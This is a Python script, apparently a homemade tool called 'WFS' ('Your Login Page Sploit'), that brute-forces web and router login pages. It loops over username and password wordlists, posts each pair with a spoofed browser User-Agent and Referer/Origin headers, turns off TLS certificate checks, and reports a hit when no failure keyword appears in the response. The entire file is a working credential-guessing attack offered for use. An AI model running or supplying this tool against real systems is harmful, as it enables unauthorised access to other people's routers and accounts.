import requests
import sys
from urllib.parse import urlparse

print("""__        _______ ____
\ \      / /  ___/ ___| YOUR
 \ \ /\ / /| |_  \___ \ LOGIN
  \ V  V / |  _|  ___) |PAGE
   \_/\_/  |_|   |____/ SPLOIT""")

usage = input("Show URL usage? y/n: ")
if usage.lower() == "y":
    print("Enter the login page URL, for example: https://site.com:1234/login-page/login.html ")
    print("- The file depends on how the login page was created, simply look at the login page URL and see if it has a file name. If not, just don't put anything after the URL.")
    print("- The port depends on whether the site supports HTTP or HTTPS. If it's on port 443, use HTTPS in the URL. If the site uses port 80, use HTTP in the URL. Or if the site has another service port, simply specify it in the URL.")
    print("URL format: http/https://<url>:<port>/<directory>/<login-file>")
else:
    pass

url = input("Router's ip (default: http://192.168.1.1): ")  # Be sure about the router ip

if not url:
    url = 'http://192.168.1.1'

# Parse URL to get base for Referer/Origin
parsed_url = urlparse(url)
base_url = f"{parsed_url.scheme}://{parsed_url.netloc}/"

expression = {"failed", "error", "incorrect", "failure", "try", "again", "invalid", "upgrade", "outdated", "browser", "denied", "unauthorized"}

# Create a session for connection reuse
session = requests.Session()
session.headers.update({
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.9',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
    'DNT': '1',
})

def brute(username, password, combinations_tested, total_combinations):
    data = {'username': username, 'password': password}
    # Dynamic Referer/Origin based on target URL
    headers = {
        'Referer': base_url,
        'Origin': base_url,
    }
    try:
        # Add timeout to prevent hanging
        response = session.post(url, data=data, headers=headers, verify=False, timeout=10)
        r_content = response.text.lower()
    except requests.exceptions.SSLError as e:
        print("SSL error:", e)
        sys.exit(1)
    except requests.exceptions.Timeout:
        print(f"\n[!] Request timeout for {username}:{password}")
        return combinations_tested
    except requests.exceptions.RequestException as e:
        print(f"\n[!] Request error: {e}")
        return combinations_tested

    combinations_tested += 1
    sys.stdout.write("\rCombinations tested: {}/{}".format(combinations_tested, total_combinations))
    sys.stdout.flush()

    if "upgrade" in r_content or "outdated" in r_content or "browser" in r_content:
        print("\nError: Page requires browser/upgrade")
        print("\rIt's recommended to use wfs-browser-input.py")
        sys.exit()

    if not any(item in r_content for item in expression):
        print("\nBrute Forcing...")
        print("[+] Username: ", username)
        print("[+] Password: ", password)
        print("Server Response:", response.text[:500])
        sys.exit()
    return combinations_tested

def main():
    combinations_tested = 0
    while True:
        usernames_file = input("Usernames file location (default: username.txt): ")
        if not usernames_file:
            usernames_file = "username.txt"
        passwords_file = input("Passwords file location (default: password.txt): ")
        if not passwords_file:
            passwords_file = "password.txt"

        try:
            with open(usernames_file, "r") as user_file:
                usernames = [u.strip() for u in user_file.readlines()]
            with open(passwords_file, "r") as pass_file:
                passwords = [p.strip() for p in pass_file.readlines()]
            break
        except FileNotFoundError:
            print("One or both files not found. Please provide valid file locations.")
        except PermissionError:
            print("Permission denied. Please check file permissions and try again.")
        except Exception as e:
            print(f"An error occurred while loading files: {e}")
    total_combinations = len(usernames) * len(passwords)
    try:
        for username in usernames:
            for password in passwords:
                combinations_tested = brute(username, password, combinations_tested, total_combinations)
    except KeyboardInterrupt:
        print("\n\033[91mExiting...\033[0m")
    finally:
        session.close()

if __name__ == '__main__':
    requests.packages.urllib3.disable_warnings()
    main()
